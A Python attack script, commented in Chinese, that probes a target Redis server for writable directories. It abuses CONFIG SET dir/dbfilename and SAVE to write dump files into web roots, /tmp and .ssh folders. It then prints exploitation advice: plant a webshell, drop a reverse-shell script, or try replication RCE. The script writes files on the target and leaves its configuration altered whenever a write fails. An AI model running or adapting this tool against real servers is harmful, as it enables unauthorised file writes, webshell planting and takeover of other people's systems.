#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
测试Redis可写入的目录
找出Redis进程有权限写入的路径
"""

import redis
import sys

def test_writable_paths(host, port, password=None):
    """测试各种可能可写的路径"""
    print("🔍 测试Redis可写入的目录\n")
    
    try:
        r = redis.Redis(
            host=host,
            port=port,
            password=password,
            socket_timeout=10,
            socket_connect_timeout=10,
            decode_responses=True
        )
        
        r.ping()
        
        # 获取当前配置
        current_dir = r.config_get('dir')['dir']
        current_dbfilename = r.config_get('dbfilename')['dbfilename']
        
        print(f"当前工作目录: {current_dir}")
        print(f"当前数据库文件: {current_dbfilename}\n")
        
        # 测试各种可能的路径
        test_paths = [
            # Web服务器路径
            '/var/www/html',
            '/var/www',
            '/usr/share/nginx/html',
            '/home/redis',
            # 临时目录
            '/tmp',
            '/var/tmp',
            # 当前目录
            current_dir,
            # 用户目录
            '/home/redis/.ssh',
            '/var/lib/redis/.ssh',
        ]
        
        writable_paths = []
        
        for path in test_paths:
            try:
                r.config_set('dir', path)
                r.config_set('dbfilename', 'test.txt')
                r.set('test', '\ntest data\n')
                r.save()
                
                print(f"✅ {path} - 可写入")
                writable_paths.append(path)
                
                # 恢复
                r.config_set('dir', current_dir)
                r.config_set('dbfilename', current_dbfilename)
                
            except Exception as e:
                print(f"❌ {path} - {str(e)[:50]}")
        
        print(f"\n{'='*60}")
        print("📊 可写入的目录:")
        print(f"{'='*60}")
        
        if writable_paths:
            for path in writable_paths:
                print(f"  ✅ {path}")
            
            print(f"\n💡 利用建议:")
            
            if '/var/www/html' in writable_paths or '/var/www' in writable_paths:
                print("  🎯 可以写入Webshell！")
                print("     1. 写入PHP/JSP webshell到web目录")
                print("     2. 通过浏览器访问webshell")
                print("     3. 执行命令获取shell")
            
            if '/tmp' in writable_paths or '/var/tmp' in writable_paths:
                print("  🎯 可以写入临时文件！")
                print("     1. 写入反弹shell脚本到/tmp")
                print("     2. 想办法执行脚本（需要其他漏洞配合）")
            
            if current_dir in writable_paths:
                print(f"  🎯 可以写入Redis工作目录！")
                print(f"     路径: {current_dir}")
                print("     可能用途有限，但可以尝试")
        else:
            print("  ❌ 没有找到可写入的目录")
            print("\n  💡 这个Redis可能:")
            print("     1. 以非常受限的用户运行")
            print("     2. 所有敏感目录都没有写入权限")
            print("     3. 需要尝试其他利用方法（主从复制RCE等）")
        
        r.close()
        
    except Exception as e:
        print(f"❌ 错误: {e}")

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("使用方法: python test_redis_writable.py <host> [port] [password]")
        sys.exit(1)
    
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 6379
    password = sys.argv[3] if len(sys.argv) > 3 else None
    
    test_writable_paths(host, port, password)
